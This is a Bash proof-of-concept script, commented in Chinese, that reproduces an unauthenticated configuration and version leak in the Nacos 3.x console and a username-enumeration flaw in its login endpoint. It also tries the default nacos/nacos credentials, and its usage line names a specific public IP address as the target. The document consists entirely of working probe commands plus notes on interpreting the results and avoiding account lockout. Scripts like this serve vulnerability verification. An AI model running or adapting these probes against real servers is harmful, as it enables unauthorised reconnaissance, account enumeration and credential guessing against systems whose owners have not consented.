#!/usr/bin/env bash
# Nacos 3.x 控制台未鉴权信息泄露 + 登录接口内部异常回显 复现脚本
# 用法: bash nacos_3x_console_state_info_leak.sh 47.84.207.221 8080
# 说明: 只读 GET + 两次登录失败尝试，无写操作。本机有 TUN/全局代理时保留 --noproxy '*'。

set -u
HOST="${1:?usage: $0 <host> [port]}"
PORT="${2:-8080}"
BASE="http://${HOST}:${PORT}"
RND="no_such_user_$(date +%s)"

hr(){ printf '\n===== %s =====\n' "$1"; }

hr "1) server/state —— 版本与运行配置（期望 200 + JSON）"
curl -s --noproxy '*' -D - "${BASE}/v3/console/server/state" | head -40

hr "2) 阴性对照：需鉴权接口（期望 403 code:10001）"
for p in "/v3/auth/user/list?pageNo=1&pageSize=10" \
         "/v3/console/core/namespace/list" \
         "/v3/console/cs/config/list"; do
  code=$(curl -s -o /dev/null -w '%{http_code}' --noproxy '*' "${BASE}${p}")
  printf '%-45s -> %s\n' "$p" "$code"
done

hr "3) 同族登录前公开端点（期望 200）"
for p in "/v3/console/server/guide" "/v3/console/server/announcement"; do
  code=$(curl -s -o /dev/null -w '%{http_code}' --noproxy '*' "${BASE}${p}")
  printf '%-40s -> %s\n' "$p" "$code"
done

hr "4) 不存在的用户名 —— 期望 500 + 'caused: User <name> not found;'"
curl -s -i --noproxy '*' -X POST "${BASE}/v3/auth/user/login" \
     -H 'Content-Type: application/x-www-form-urlencoded' \
     --data "username=${RND}&password=x" | head -20

hr "5) 默认账号 nacos —— 对照分支（期望 403 通用文案）"
curl -s -i --noproxy '*' -X POST "${BASE}/v3/auth/user/login" \
     -H 'Content-Type: application/x-www-form-urlencoded' \
     --data 'username=nacos&password=nacos' | head -20

hr "判读"
cat <<'EOF'
成立条件（全部满足）:
  - 第 1 步 200 + application/json，正文含 "version":"3.x.y" 与 auth_enabled/startup_mode/datasource_platform
  - 第 2 步对照 403 code:10001（证明不是全站放行）
  - 第 4 步 500 且回显 "caused: User ... not found;"
  - 第 4/5 步状态码或文案稳定分叉
不成立/需排除:
  - state 返回 401/403/HTML 登录页  → 已修复或被前置网关拦截
  - state 返回 404                   → 换路径（2.x: /nacos/v1/console/server/state）
  - 拿到的是代理拦截页                → 加 --noproxy '*' / 换出口，看 Content-Type+Length
注意:
  - 第 5 步的 403 分支不能直接断言"nacos 用户存在"，需另取已知存在的账号做 ground truth
  - 口令固定用错误值，避免触发账号锁定
EOF